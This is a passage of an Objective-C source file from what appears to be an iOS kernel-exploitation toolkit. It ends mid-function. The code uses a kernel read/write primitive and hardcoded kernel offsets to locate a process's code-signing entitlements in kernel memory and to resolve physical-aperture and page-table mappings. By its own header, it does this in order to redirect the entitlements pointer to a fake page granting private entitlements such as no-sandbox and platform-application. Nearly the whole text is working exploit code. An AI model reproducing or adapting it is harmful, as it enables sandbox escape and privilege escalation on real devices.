// krw_entitlement.m
//
// Cyanide KRW port of cetacean's hosted_overlay entitlement borrow
// (OSEntitlementsReadOnly redirect). Differences from the krw-engine version:
//   - reads/writes go through Cyanide's krw_kreadbuf / krw_kwritebuf
//   - process lookup uses Cyanide's proc_find / proc_find_by_name / proc_task /
//     task_get_vm_map
//   - the physical-aperture count/table globals come from Cyanide's KRWContext
//     target (socketApertureCountPointer / socketApertureTablePointer + slide)
//   - the app-owned fake ReadOnly page is exposed through the kernel physical
//     aperture using app/pm_walk.c + the aperture range table (same PM walk as
//     the krw-engine implementation).
// No read-only kernel zone (cs_blob / amfi OSEntitlements) is written; only
// this process's own OSEntitlements H+0x10 readOnly pointer is redirected,
// and restored on demand / before shutdown.

#import "krw_entitlement.h"
#import "cyanide_minimal.h"
#import "pm_walk.h"

#import "../vendor/cyanide/Cyanide/kexploit/krw.h"
#import "../vendor/cyanide/Cyanide/kexploit/kutils.h"
#import "../vendor/cyanide/Cyanide/kexploit/offsets.h"
#import "../vendor/cyanide/Cyanide/kexploit/kernel_session.h"
#import "../vendor/cyanide/Cyanide/kexploit/xpaci.h"
#import "../vendor/cyanide/Cyanide/terminus/sources/krw/krw.h"
#import "../vendor/cyanide/Cyanide/terminus/sources/krw/krw_api_internal.h"

#import <Foundation/Foundation.h>
#import <objc/runtime.h>
#import <errno.h>
#import <stddef.h>
#import <stdarg.h>
#import <stdlib.h>
#import <string.h>
#import <sys/mman.h>
#import <unistd.h>

extern int csops(pid_t pid, unsigned int ops, void *useraddr, size_t usersize);
enum {
    KRWEntCSOpsStatus = 0,
    KRWEntCSOpsEntitlementsBlob = 7,
};

// Offsets verified by the krw-engine 24B156 entitlement probe (same kernel
// build as this target: iPhone18,3 / iOS 27.2.1 24B156).
static const uint32_t KRWEntProcTextVpOffset = 0x538;
static const uint32_t KRWEntUbcInfoVnodeOffset = 0x10;
static const uint32_t KRWEntUbcInfoCsBlobsOffset = 0x50;
static const uint32_t KRWEntCSBlobReadSize = 0x180;
static const uint32_t KRWEntReadOnlySize = 0xF0;
static const uint32_t KRWEntEntitlementsObjectSize = 0x28;

static const uint64_t KRWEntMaxKernelReadSize = 0x40000;
static const uint64_t KRWEntMaxNSDataLength = 0x40000;
static const uint64_t KRWEntMaxCSOpsSize = 0x100000;
static const uint64_t KRWEntMaxCStringLength = 256;

// PM walk / physical aperture constants (24B156, 42-bit kernel VA, 16 KiB pages).
static const uint64_t KRWEntPageSize = 0x4000ULL;
static const uint64_t KRWEntPageMask = 0x3fffULL;
static const uint64_t KRWEntVMMapPmapOffset = 0x58;
static const uint64_t KRWEntPmapRootVAOffset = 0;
static const uint64_t KRWEntPmapRootPAOffset = 8;
static const uint64_t KRWEntTableMask = 0x0000ffffffffc000ULL;
static const uint64_t KRWEntTagMask = 0x0f00000000000000ULL;
static const uint64_t KRWEntAperturePrefix = 0xfffffdULL;
static const unsigned KRWEntMaxApertureRanges = 64;

static NSString *const KRWEntWindowHostingKey =
    @"com.apple.springboard.accessibility-window-hosting";
static NSString *const KRWEntDisplayableKey =
    @"com.apple.QuartzCore.displayable-context";
static NSString *const KRWEntSecureModeKey =
    @"com.apple.QuartzCore.secure-mode";

static NSString *KRWEntHex(uint64_t value) {
    return [NSString stringWithFormat:@"0x%016llx", value];
}

static void KRWEntLog(NSString *format, ...) NS_FORMAT_FUNCTION(1, 2);
static void KRWEntLog(NSString *format, ...) {
    va_list args;
    va_start(args, format);
    NSString *line = [[NSString alloc] initWithFormat:format arguments:args];
    va_end(args);
    if (!line.length) return;
    KRECyanideMinimalLogLine([@"[ent] " stringByAppendingString:line]);
}

static NSArray<NSString *> *KRWEntRelevantKeys(void) {
    return @[
        KRWEntWindowHostingKey,
        KRWEntDisplayableKey,
        KRWEntSecureModeKey,
        @"com.apple.QuartzCore.global-capture",
        @"com.apple.QuartzCore.system-layers",
        @"com.apple.backboard.client",
        @"com.apple.private.security.no-sandbox",
        @"platform-application",
        @"com.apple.private.kernel.jetsam",
        @"com.apple.private.memorystatus",
        @"com.apple.private.hid.client.event-dispatch",
    ];
}

// ---------------------------------------------------------------------------
// Pointer and bounded kernel read helpers
// ---------------------------------------------------------------------------

typedef struct {
    uint64_t raw;
    uint64_t canonical;
    uint64_t access;
} KRWEntPointer;

static BOOL KRWEntDecodePointer(uint64_t raw, KRWEntPointer *out) {
    if (!raw) return NO;
    if ((raw >> 40) == KRWEntAperturePrefix) {
        if (out) {
            out->raw = raw;
            out->canonical = raw;
            out->access = raw;
        }
        return YES;
    }
    const uint64_t mask = 0x3ffffffffffULL; // 42-bit kernel VA
    uint64_t canonical = raw & mask;
    if (canonical & (UINT64_C(1) << 41)) canonical |= ~mask;
    uint64_t top = canonical >> 32;
    if (canonical == 0 || top < 0xfffffc00ULL || top > 0xfffffeffULL) {
        return NO;
    }
    if (out) {
        out->raw = raw;
        out->canonical = canonical;
        out->access = (canonical & ~KRWEntTagMask) | (raw & KRWEntTagMask);
    }
    return YES;
}

static BOOL KRWEntIsKernelAddress(uint64_t address) {
    if (!address || address == UINT64_MAX) return NO;
    uint64_t normalized = address | 0x0f00000000000000ULL;
    return (normalized & 0xffff800000000000ULL) == 0xffff800000000000ULL;
}

static BOOL KRWEntRead(uint64_t address, void *buffer, size_t size) {
    if (!buffer || size == 0 || size > KRWEntMaxKernelReadSize) return NO;
    uint64_t end = 0;
    if (!KRWEntIsKernelAddress(address) ||
        __builtin_add_overflow(address, (uint64_t)size - 1, &end) ||
        !KRWEntIsKernelAddress(end)) {
        return NO;
    }
    return krw_kreadbuf(address, buffer, size) == KRWStatusOK;
}

static BOOL KRWEntRead64Raw(uint64_t address, uint64_t *value) {
    if (!value || (address & 7ULL) != 0) return NO;
    return KRWEntRead(address, value, sizeof(*value));
}

static BOOL KRWEntFollowRaw64(uint64_t address, KRWEntPointer *out) {
    uint64_t raw = 0;
    if (!KRWEntRead64Raw(address, &raw)) return NO;
    return KRWEntDecodePointer(raw, out);
}

static NSString *KRWEntReadCString(uint64_t address, size_t maxLength) {
    if (!address || maxLength == 0) return @"";
    if (maxLength > KRWEntMaxCStringLength) maxLength = KRWEntMaxCStringLength;
    NSMutableData *data = [NSMutableData dataWithLength:maxLength];
    if (!KRWEntRead(address, data.mutableBytes, maxLength)) return @"";
    const char *bytes = data.bytes;
    size_t length = strnlen(bytes, maxLength);
    if (length == 0) return @"";
    NSString *string = [[NSString alloc] initWithBytes:bytes
                                                length:length
                                              encoding:NSUTF8StringEncoding];
    return string ?: @"";
}

static NSData *KRWEntReadData(uint64_t address, size_t length) {
    if (!address || length == 0 || length > KRWEntMaxNSDataLength) return nil;
    NSMutableData *data = [NSMutableData dataWithLength:length];
    if (!KRWEntRead(address, data.mutableBytes, length)) return nil;
    return [data copy];
}

static uint32_t KRWEntBe32(const void *bytes) {
    const uint8_t *b = bytes;
    return ((uint32_t)b[0] << 24) | ((uint32_t)b[1] << 16) |
           ((uint32_t)b[2] << 8) | (uint32_t)b[3];
}

static BOOL KRWEntDataContainsKey(NSData *data, NSString *key) {
    if (!data.length || !key.length) return NO;
    NSData *needle = [key dataUsingEncoding:NSUTF8StringEncoding];
    return [data rangeOfData:needle options:0
                       range:NSMakeRange(0, data.length)].location != NSNotFound;
}

// ---------------------------------------------------------------------------
// csops helpers
// ---------------------------------------------------------------------------

static NSString *KRWEntCSOpsEntitlementsXML(pid_t pid, int *outRC, int *outErrno) {
    size_t capacity = 1 << 16;
    uint8_t *buffer = calloc(1, capacity);
    if (!buffer) return nil;
    errno = 0;
    int rc = csops(pid, KRWEntCSOpsEntitlementsBlob, buffer, capacity);
    int savedErrno = errno;
    if (outRC) *outRC = rc;
    if (outErrno) *outErrno = savedErrno;
    if (rc != 0 && savedErrno == ERANGE) {
        uint32_t needed = KRWEntBe32(buffer + 4);
        if (needed > 8 && needed <= KRWEntMaxCSOpsSize) {
            uint8_t *retry = realloc(buffer, needed);
            if (retry) {
                buffer = retry;
                capacity = needed;
                errno = 0;
                rc = csops(pid, KRWEntCSOpsEntitlementsBlob, buffer, needed);
                savedErrno = errno;
                if (outRC) *outRC = rc;
                if (outErrno) *outErrno = savedErrno;
            }
        }
    }
    NSString *result = nil;
    if (rc == 0 && capacity >= 8) {
        uint32_t length = KRWEntBe32(buffer + 4);
        if (length > 8 && length <= capacity) {
            result = [[NSString alloc] initWithBytes:buffer + 8
                                              length:length - 8
                                            encoding:NSUTF8StringEncoding] ?: @"";
        }
    }
    free(buffer);
    return result;
}

// ---------------------------------------------------------------------------
// proc -> p_textvp -> vnode -> ubc_info -> cs_blob -> OSEntitlements (H/R)
// ---------------------------------------------------------------------------

typedef struct {
    KRWEntPointer proc;
    KRWEntPointer textVp;
    KRWEntPointer vnode;
    uint32_t vnodeUbcInfoOffset;
    KRWEntPointer ubcInfo;
    uint32_t ubcInfoCsBlobsOffset;
    KRWEntPointer csBlob;
} KRWEntChain;

typedef struct {
    BOOL valid;
    KRWEntPointer H;
    KRWEntPointer R;
    uint32_t hReadOnlyFieldOffset;
    uint64_t hReadOnlyRaw;
    uint64_t ownerRaw;
    uint32_t csbEntitlementsFieldOffset;
} KRWEntEntitlements;

static BOOL KRWEntCheckEntitlementsCandidate(KRWEntPointer candidate,
                                              KRWEntEntitlements *out) {
    uint8_t hBytes[KRWEntEntitlementsObjectSize];
    if (!KRWEntRead(candidate.access, hBytes, sizeof(hBytes))) return NO;
    uint64_t rawR = *(uint64_t *)(hBytes + 0x10);
    KRWEntPointer R;
    if (!KRWEntDecodePointer(rawR, &R)) return NO;
    uint8_t rOwner[8];
    if (!KRWEntRead(R.access, rOwner, sizeof(rOwner))) return NO;
    uint64_t ownerRaw = *(uint64_t *)rOwner;
    KRWEntPointer owner;
    if (!KRWEntDecodePointer(ownerRaw, &owner) ||
        owner.canonical != candidate.canonical) {
        return NO;
    }
    if (out) {
        memset(out, 0, sizeof(*out));
        out->valid = YES;
        out->H = candidate;
        out->R = R;
        out->hReadOnlyFieldOffset = 0x10;
        out->hReadOnlyRaw = rawR;
        out->ownerRaw = ownerRaw;
    }
    return YES;
}

static BOOL KRWEntResolveVnodeToCSBlob(KRWEntPointer vnode, KRWEntChain *chain) {
    uint8_t vnodeBytes[0x220];
    if (!KRWEntRead(vnode.access, vnodeBytes, sizeof(vnodeBytes))) return NO;
    for (uint32_t off = 0x8; off + 8 <= sizeof(vnodeBytes); off += 8) {
        uint64_t raw = 0;
        memcpy(&raw, vnodeBytes + off, sizeof(raw));
        KRWEntPointer ubc;
        if (!KRWEntDecodePointer(raw, &ubc)) continue;
        uint8_t ubcBytes[0x60];
        if (!KRWEntRead(ubc.access, ubcBytes, sizeof(ubcBytes))) continue;
        KRWEntPointer uiVnode;
        if (!KRWEntDecodePointer(
                *(uint64_t *)(ubcBytes + KRWEntUbcInfoVnodeOffset), &uiVnode) ||
            uiVnode.canonical != vnode.canonical) {
            continue;
        }
        KRWEntPointer csBlob;
        if (!KRWEntDecodePointer(
                *(uint64_t *)(ubcBytes + KRWEntUbcInfoCsBlobsOffset), &csBlob)) {
            continue;
        }
        uint8_t blobHead[0x20];
        if (!KRWEntRead(csBlob.access, blobHead, sizeof(blobHead))) continue;
        KRWEntPointer csbVnode;
        if (!KRWEntDecodePointer(*(uint64_t *)(blobHead + 8), &csbVnode) ||
            csbVnode.canonical != vnode.canonical) {
            continue;
        }
        chain->vnode = vnode;
        chain->vnodeUbcInfoOffset = off;
        chain->ubcInfo = ubc;
        chain->ubcInfoCsBlobsOffset = KRWEntUbcInfoCsBlobsOffset;
        chain->csBlob = csBlob;
        return YES;
    }
    return NO;
}

static BOOL KRWEntResolveProcChain(KRWEntPointer proc, KRWEntChain *chain,
                                   NSString **error) {
    memset(chain, 0, sizeof(*chain));
    chain->proc = proc;
    KRWEntPointer textVp;
    if (KRWEntFollowRaw64(proc.access + KRWEntProcTextVpOffset, &textVp) &&
        KRWEntResolveVnodeToCSBlob(textVp, chain)) {
        chain->textVp = textVp;
        return YES;
    }
    // Fallback: scan proc fields around the expected p_textvp offset.
    uint8_t procBytes[0x120];
    const uint32_t scanStart = KRWEntProcTextVpOffset - 0x40;
    if (KRWEntRead(proc.access + scanStart, procBytes, sizeof(procBytes))) {
        for (uint32_t off = 0; off + 8 <= sizeof(procBytes); off += 8) {
            KRWEntPointer candidate;
            if (!KRWEntDecodePointer(*(uint64_t *)(procBytes + off),
                                     &candidate)) {
                continue;
            }
            if (KRWEntResolveVnodeToCSBlob(candidate, chain)) {
                chain->textVp = candidate;
                KRWEntLog(@"p_textvp resolved via fallback offset 0x%x (expected 0x%x) -> %@",
                          scanStart + off, KRWEntProcTextVpOffset,
                          KRWEntHex(candidate.canonical));
                return YES;
            }
        }
    }
    if (error) {
        *error = @"proc->p_textvp -> vnode -> ubc_info -> cs_blob did not resolve";
    }
    return NO;
}

static BOOL KRWEntFindEntitlements(KRWEntChain *chain,
                                   KRWEntEntitlements *out,
                                   NSString **error) {
    uint8_t blobBytes[KRWEntCSBlobReadSize];
    if (!KRWEntRead(chain->csBlob.access, blobBytes, sizeof(blobBytes))) {
        if (error) *error = @"cs_blob read failed";
        return NO;
    }
    BOOL found = NO;
    for (uint32_t off = 0x80; off + 8 <= sizeof(blobBytes); off += 8) {
        uint64_t raw = 0;
        memcpy(&raw, blobBytes + off, sizeof(raw));
        if (!raw) continue;
        KRWEntPointer candidate;
        if (!KRWEntDecodePointer(raw, &candidate)) continue;
        if (candidate.canonical == chain->csBlob.canonical ||
            candidate.canonical == chain->vnode.canonical) {
            continue;
        }
        KRWEntEntitlements ents;
        if (KRWEntCheckEntitlementsCandidate(candidate, &ents)) {
            ents.csbEntitlementsFieldOffset = off;
            *out = ents;
            KRWEntLog(@"OSEntitlements at cs_blob+0x%x H=%@ R=%@ rawR=%@ owner=%@",
                      off, KRWEntHex(ents.H.canonical),
                      KRWEntHex(ents.R.canonical),
                      KRWEntHex(ents.hReadOnlyRaw),
                      KRWEntHex(ents.ownerRaw));
            found = YES;
            break;
        }
    }
    if (!found && error) *error = @"OSEntitlements object not found in cs_blob";
    return found;
}

// ---------------------------------------------------------------------------
// OSEntitlementsReadOnly inspection (DER / XML embedded entitlement blobs)
// ---------------------------------------------------------------------------

static NSDictionary<NSString *, id> *KRWEntInspectReadOnly(KRWEntPointer R) {
    NSMutableDictionary *result = [NSMutableDictionary dictionary];
    uint8_t rBytes[KRWEntReadOnlySize];
    if (!KRWEntRead(R.access, rBytes, sizeof(rBytes))) {
        result[@"error"] = @"OSEntitlementsReadOnly read failed";
        return result;
    }
    uint64_t ownerRaw = *(uint64_t *)(rBytes + 0x00);
    uint64_t derStartA = *(uint64_t *)(rBytes + 0x30);
    uint64_t derEndA = *(uint64_t *)(rBytes + 0x38);
    uint64_t legDerStartA = *(uint64_t *)(rBytes + 0xB0);
    uint64_t legDerEndA = *(uint64_t *)(rBytes + 0xB8);
    uint64_t identityA = *(uint64_t *)(rBytes + 0xD8);
    uint64_t blobA = *(uint64_t *)(rBytes + 0xE0);
    result[@"owner_raw"] = KRWEntHex(ownerRaw);
    result[@"der_start_raw"] = KRWEntHex(derStartA);
    result[@"der_end_raw"] = KRWEntHex(derEndA);
    result[@"blob_e0_raw"] = KRWEntHex(blobA);

    NSMutableArray<NSData *> *blobs = [NSMutableArray array];

    KRWEntPointer derStart = {0}, derEnd = {0};
    if (KRWEntDecodePointer(derStartA, &derStart) &&
        KRWEntDecodePointer(derEndA, &derEnd) &&
        derEnd.canonical > derStart.canonical &&
        derEnd.canonical - derStart.canonical <= 0x10000) {
        size_t length = (size_t)(derEnd.canonical - derStart.canonical);
        NSData *der = KRWEntReadData(derStart.access, length);
        result[@"der_length"] = @(length);
        if (der) {
            [blobs addObject:der];
            result[@"der_has_displayable"] =
                @(KRWEntDataContainsKey(der, KRWEntDisplayableKey));
        }
    } else {
        result[@"der_length"] = @0;
    }

    KRWEntPointer legStart = {0}, legEnd = {0};
    if (KRWEntDecodePointer(legDerStartA, &legStart) &&
        KRWEntDecodePointer(legDerEndA, &legEnd) &&
        legEnd.canonical > legStart.canonical &&
        legEnd.canonical - legStart.canonical <= 0x10000 &&
        legStart.canonical != derStart.canonical) {
        size_t length = (size_t)(legEnd.canonical - legStart.canonical);
        NSData *der = KRWEntReadData(legStart.access, length);
        result[@"legacy_der_length"] = @(length);
        if (der) [blobs addObject:der];
    }

    KRWEntPointer blobPtr = {0};
    if (KRWEntDecodePointer(blobA, &blobPtr)) {
        uint8_t head[8];
        if (KRWEntRead(blobPtr.access, head, sizeof(head))) {
            uint32_t magic = KRWEntBe32(head);
            uint32_t length = KRWEntBe32(head + 4);
            result[@"blob_e0_magic"] = KRWEntHex(magic);
            result[@"blob_e0_length"] = @(length);
            if ((magic == 0xfade7171 || magic == 0xfade7172) &&
                length >= 8 && length <= 0x10000) {
                NSData *blob = KRWEntReadData(blobPtr.access, length);
                if (blob) {
                    NSData *payload = [blob subdataWithRange:
                        NSMakeRange(8, blob.length - 8)];
                    [blobs addObject:payload];
                    if (magic == 0xfade7171) {
                        NSString *xml = [[NSString alloc] initWithData:payload
                            encoding:NSUTF8StringEncoding];
                        if (xml.length) {
                            result[@"blob_e0_xml_length"] = @(xml.length);
                            result[@"blob_e0_xml_prefix"] =
                                [xml substringToIndex:MIN((NSUInteger)240, xml.length)];
                        }
                    }
                }
            }
        }
    }

    KRWEntPointer identity = {0};
    if (KRWEntDecodePointer(identityA, &identity)) {
        NSString *identityString = KRWEntReadCString(identity.access, 128);
        if (identityString.length) result[@"identity"] = identityString;
    }

    NSMutableDictionary<NSString *, NSNumber *> *keyPresence =
        [NSMutableDictionary dictionary];
    for (NSString *key in KRWEntRelevantKeys()) {
        BOOL present = NO;
        for (NSData *blob in blobs) {
            if (KRWEntDataContainsKey(blob, key)) {
                present = YES;
                break;
            }
        }
        keyPresence[key] = @(present);
    }
    result[@"entitlement_keys"] = keyPresence;
    BOOL hasHosting = [keyPresence[KRWEntWindowHostingKey] boolValue];
    BOOL hasDisplayable = [keyPresence[KRWEntDisplayableKey] boolValue];
    BOOL hasSecure = [keyPresence[KRWEntSecureModeKey] boolValue];
    result[@"has_hosting_key"] = @(hasHosting);
    result[@"has_displayable_key"] = @(hasDisplayable);
    result[@"has_secure_mode_key"] = @(hasSecure);
    return result;
}

static NSString *KRWEntKeySummary(NSDictionary *readonly) {
    NSDictionary *keys = readonly[@"entitlement_keys"];
    if (![keys isKindOfClass:NSDictionary.class]) return @"keys=?";
    return [NSString stringWithFormat:
        @"keys[hosting=%d displayable=%d secure=%d backboard=%d no_sandbox=%d platform=%d jetsam=%d memorystatus=%d hid=%d]",
        [keys[KRWEntWindowHostingKey] boolValue],
        [keys[KRWEntDisplayableKey] boolValue],
        [keys[KRWEntSecureModeKey] boolValue],
        [keys[@"com.apple.backboard.client"] boolValue],
        [keys[@"com.apple.private.security.no-sandbox"] boolValue],
        [keys[@"platform-application"] boolValue],
        [keys[@"com.apple.private.kernel.jetsam"] boolValue],
        [keys[@"com.apple.private.memorystatus"] boolValue],
        [keys[@"com.apple.private.hid.client.event-dispatch"] boolValue]];
}

// ---------------------------------------------------------------------------
// Physical aperture + page-table walk for an app-owned user page
// ---------------------------------------------------------------------------

static uint32_t KRWEntKernelVABits(void) {
    KRWInfo info = krw_info();
    return (info.kernelBase >> 40) == 0xffffff ? 39 : 42;
}

static BOOL KRWEntPhysicalApertureGlobals(uint64_t *countPtrAddrOut,
                                           uint64_t *tablePtrAddrOut,
                                           NSString **error) {
    if (countPtrAddrOut) *countPtrAddrOut = 0;
    if (tablePtrAddrOut) *tablePtrAddrOut = 0;
    if (!krw_is_ready()) {
        if (error) *error = @"KRW is not ready";
        return NO;
    }
    uint64_t countUnslid = 0, tableUnslid = 0, slide = 0;
    BOOL ok = NO;
    NSString *fail = nil;
    NSRecursiveLock *lock = KRWAPILock();
    [lock lock];
    @try {
        KRWContext *ctx = KRWAPIContext();
        if (!ctx) {
            fail = @"KRW context unavailable";
        } else {
            slide = [ctx slide];
            Ivar targetIvar = class_getInstanceVariable(
                objc_getClass("KRWContext"), "_target");
            if (!targetIvar) {
                fail = @"KRWContext _target ivar not found";
            } else {
                const uint8_t *base = (const uint8_t *)(__bridge const void *)ctx;
                const KRWTarget *target =
                    (const KRWTarget *)(base + ivar_getOffset(targetIvar));
                countUnslid = target->socketApertureCountPointer;
                tableUnslid = target->socketApertureTablePointer;
                ok = YES;
            }
        }
    } @catch (NSException *exception) {
        fail = [NSString stringWithFormat:@"exception %@", exception.name];
        ok = NO;
    } @finally {
        [lock unlock];
    }
    if (!ok) {
        if (error) *error = fail ?: @"KRW context unavailable";
        return NO;
    }
    KRWEntLog(@"aperture globals unslid count=%@ table=%@ slide=%@",
              KRWEntHex(countUnslid), KRWEntHex(tableUnslid), KRWEntHex(slide));
    if (!countUnslid || !tableUnslid) {
        if (error) {
            *error = @"Cyanide KRW target has no socket aperture globals (unsupported carrier?)";
        }
        return NO;
    }
    if (countPtrAddrOut) *countPtrAddrOut = countUnslid + slide;
    if (tablePtrAddrOut) *tablePtrAddrOut = tableUnslid + slide;
    return YES;
}

typedef struct {
    uint64_t physicalStart;
    uint64_t virtualStart;
    uint64_t pageCount;
    BOOL loaded;
} KRWEntApertureRange;

typedef struct {
    uint32_t vaBits;
    uint64_t countPointerAddress;
    uint64_t tablePointerAddress;
    uint64_t tablePointer;
    unsigned rangeCount;
    BOOL rangeCountLoaded;
    KRWEntApertureRange ranges[KRWEntMaxApertureRanges];
    KREWalkState walk;
} KRWEntPMContext;

static uint64_t KRWEntCanonicalize(uint64_t raw, uint32_t bits) {
    if (bits != 39 && bits != 42) return 0;
    const uint64_t mask = (UINT64_C(1) << bits) - 1;
    uint64_t value = raw & mask;
    if (value & (UINT64_C(1) << (bits - 1))) value |= ~mask;
    return value;
}

static uint64_t KRWEntPointerForAccess(uint64_t raw, uint32_t bits) {
    const uint64_t canonical = KRWEntCanonicalize(raw, bits);
    return bits == 42 ?
        (canonical & ~KRWEntTagMask) | (raw & KRWEntTagMask) : canonical;
}

static BOOL KRWEntIsAperturePointer(uint64_t value, uint32_t bits) {
    return bits == 42 && value != 0 && value != UINT64_MAX &&
        (value >> 40) == KRWEntAperturePrefix;
}

static BOOL KRWEntIsKernelPointer(uint64_t value, uint32_t bits) {
    const uint64_t canonical = KRWEntCanonicalize(value, bits);
    if (!canonical) return NO;
    const uint64_t top = canonical >> 32;
    return bits == 39 ?
        (top >= UINT64_C(0xffffffc0) && top <= UINT64_C(0xfffffff0)) :
        (top >= UINT64_C(0xfffffc00) && top <= UINT64_C(0xfffffeff));
}

static uint64_t KRWEntMappingPointer(uint64_t raw, uint32_t bits) {
    return KRWEntIsAperturePointer(raw, bits) ? raw :
        KRWEntPointerForAccess(raw, bits);
}

static BOOL KRWEntIsMappingPointer(uint64_t value, uint32_t bits) {
    return KRWEntIsAperturePointer(value, bits) ||
        KRWEntIsKernelPointer(value, bits);
}

static BOOL KRWEntReadPointer(uint64_t address, uint32_t bits, uint64_t *value) {
    uint64_t raw = 0;
    if (!KRWEntRead64Raw(address, &raw)) return NO;
    uint64_t resolved = KRWEntPointerForAccess(raw, bits);
    if (!KRWEntIsKernelPointer(resolved, bits)) return NO;
    if (value) *value = resolved;
    return YES;
}

static BOOL KRWEntLoadApertureRanges(KRWEntPMContext *context, NSString **error) {
    if (context->rangeCountLoaded) return YES;
    uint64_t countPointer = 0, countWord = 0, tablePointer = 0;
    if (!KRWEntReadPointer(context->countPointerAddress, context->vaBits,
                           &countPointer) ||
        !KRWEntRead64Raw(countPointer, &countWord) ||
        !KRWEntReadPointer(context->tablePointerAddress, context->vaBits,
                           &tablePointer)) {
        if (error) *error = @"physical-aperture globals could not be read";
        return NO;
    }
    if (countWord == 0 || countWord > KRWEntMaxApertureRanges) {
        if (error) {
            *error = [NSString stringWithFormat:
                @"physical-aperture range count is invalid: %llu",
                (unsigned long long)countWord];
        }
        return NO;
    }
    if (!KRWEntIsMappingPointer(tablePointer, context->vaBits)) {
        if (error) *error = @"physical-aperture range table pointer is invalid";
        return NO;
    }
    context->tablePointer = tablePointer;
    context->rangeCount = (unsigned)countWord;
    context->rangeCountLoaded = YES;
    KRWEntLog(@"aperture ranges count=%u table=%@", context->rangeCount,
              KRWEntHex(tablePointer));
    return YES;
}

static BOOL KRWEntMapPhysicalAny(KRWEntPMContext *context, uint64_t physical,
                                 uint64_t *alias, NSString **error) {
    if (!physical || (physical >> 48) != 0) {
        if (error) {
            *error = [NSString stringWithFormat:
                @"physical address %@ is invalid", KRWEntHex(physical)];
        }
        return NO;
    }
    uint64_t pagePhysical = physical & ~KRWEntPageMask;
    uint64_t pageOffset = physical & KRWEntPageMask;
    if (!KRWEntLoadApertureRanges(context, error)) return NO;
    for (unsigned index = 0; index < context->rangeCount; ++index) {
        KRWEntApertureRange *range = &context->ranges[index];
        uint64_t entry = context->tablePointer + (uint64_t)index * 24;
        if (!range->loaded) {
            uint64_t start = 0, virtualStartRaw = 0, pageCount = 0;
            if (!KRWEntRead64Raw(entry, &start) ||
                !KRWEntRead64Raw(entry + 8, &virtualStartRaw) ||
                !KRWEntRead64Raw(entry + 16, &pageCount)) {
                if (error) *error = @"physical-aperture range entry could not be read";
                return NO;
            }
            uint64_t virtualStart =
                KRWEntMappingPointer(virtualStartRaw, context->vaBits);
            if (!KRWEntIsMappingPointer(virtualStart, context->vaBits) ||
                (virtualStart & KRWEntPageMask) != 0) {
                if (error) *error = @"physical-aperture mapped start is invalid";
                return NO;
            }
            range->physicalStart = start;
            range->virtualStart = virtualStart;
            range->pageCount = pageCount;
            range->loaded = YES;
        }
        uint64_t span = 0, end = 0;
        if (!range->physicalStart ||
            (range->physicalStart & KRWEntPageMask) != 0 ||
            range->pageCount == 0 || range->pageCount > 0x100000 ||
            __builtin_mul_overflow(range->pageCount, KRWEntPageSize, &span) ||
            __builtin_add_overflow(range->physicalStart, span, &end)) {
            if (error) *error = @"physical-aperture range bounds are invalid";
            return NO;
        }
        if (pagePhysical < range->physicalStart || pagePhysical >= end) continue;
        uint64_t mapped = 0;
        if (__builtin_add_overflow(range->virtualStart,
                                   pagePhysical - range->physicalStart,
                                   &mapped) ||
            __builtin_add_overflow(mapped, pageOffset, &mapped) ||
            !KRWEntIsMappingPointer(mapped, context->vaBits)) {
            if (error) *error = @"physical-aperture alias is outside the kernel space";
            return NO;
        }
        if (alias) *alias = mapped;
        return YES;
    }
    if (error) {
        *error = [NSString stringWithFormat:
            @"physical page %@ is absent from the aperture ranges",
            KRWEntHex(pagePhysical)];
    }
    return NO;
}

static BOOL KRWEntMapPhysical(KRWEntPMContext *context, uint64_t physical,
                              uint64_t *alias, NSString **error) {
    if (!physical || (physical & KRWEntPageMask) != 0) {
        if (error) {
            *error = [NSString stringWithFormat:
                @"physical address %@ is not a 16 KiB page", KRWEntHex(physical)];
        }
        return NO;
    }
    return KRWEntMapPhysicalAny(context, physical, alias, error);
}

static uint64_t KRWEntWalkRead64(void *rawContext, uint64_t address,
                                 uint64_t *value) {
    (void)rawContext;
    return KRWEntRead64Raw(address, value) ? 1 : 0;
}

static int KRWEntWalkMapPhysical(void *rawContext, uint64_t physical,
                                 uint64_t *alias) {
    KRWEntPMContext *context = rawContext;
    return KRWEntMapPhysicalAny(context, physical, alias, NULL) ? 0 : -1;
}

static BOOL KRWEntTranslate(KRWEntPMContext *context, uint64_t va,
                            uint64_t *physical, NSString **error) {
    KREWalkOps ops = {
        .read64 = KRWEntWalkRead64,
        .map_physical = KRWEntWalkMapPhysical,
        .ctx = context,
    };
    uint64_t result = 0;
    int status = krewalk_translate(&context->walk, &ops, va, &result);
    if (status != KREWALK_OK) {
        if (error) {
            *error = [NSString stringWithFormat:
                @"page-table walk failed for %@: %s", KRWEntHex(va),
                krewalk_error_string(status)];
        }
        return NO;
    }
    if (physical) *physical = result;
    return YES;
}

static BOOL KRWEntResolvePMContext(pid_t pid, KRWEntPMContext *context,
                                   NSString **error) {
    memset(context, 0, sizeof(*context));
    context->vaBits = KRWEntKernelVABits();
    if (context->vaBits != 42) {
        if (error) *error = @"process memory walk requires the 42-bit kernel target";
        return NO;
    }
    if (!KRWEntPhysicalApertureGlobals(&context->countPointerAddress,
                                       &context->tablePointerAddress, error)) {
        return NO;
    }
    uint64_t proc = proc_find(pid);
    if (!KRWEntIsKernelAddress(proc)) {
        if (error) *error = [NSString stringWithFormat:@"proc_find(%d) failed", pid];
        return NO;
    }
    uint64_t task = proc_task(proc);
    if (!KRWEntIsKernelAddress(task)) {
        if (error) *error = @"proc_task failed";
        return NO;
    }
    uint64_t map = task_get_vm_map(task);
    if (!KRWEntIsKernelAddress(map)) {
        if (error) *error = @"task_get_vm_map failed";
        return NO;
    }
    uint64_t pmap = 0;
    if (!KRWEntReadPointer(map + KRWEntVMMapPmapOffset, context->vaBits,
                           &pmap)) {
        if (error) *error = @"vm_map->pmap did not resolve";
        return NO;
    }
    uint64_t rawRootVA = 0, rawRootPA = 0;
    if (!KRWEntRead64Raw(pmap + KRWEntPmapRootVAOffset, &rawRootVA) ||
        !KRWEntRead64Raw(pmap + KRWEntPmapRootPAOffset, &rawRootPA)) {
        if (error) *error = @"pmap root fields could not be read";
        return NO;
    }
    if (!rawRootVA && !rawRootPA) {
        if (error) *error = @"pmap root is empty";
        return NO;
    }
    KRWEntLog(@"pm context pid=%d proc=%@ task=%@ map=%@ pmap=%@ rootVA=%@ rootPA=%@",
              pid, KRWEntHex(proc), KRWEntHex(task), KRWEntHex(map),
              KRWEntHex(pmap), KRWEntHex(rawRootVA), KRWEntHex(rawRootPA));
    krewalk_state_init(&context->walk, context->vaBits);
    if (rawRootVA) {
        uint64_t rootVirtual = KRWEntMappingPointer(rawRootVA, context->vaBits);
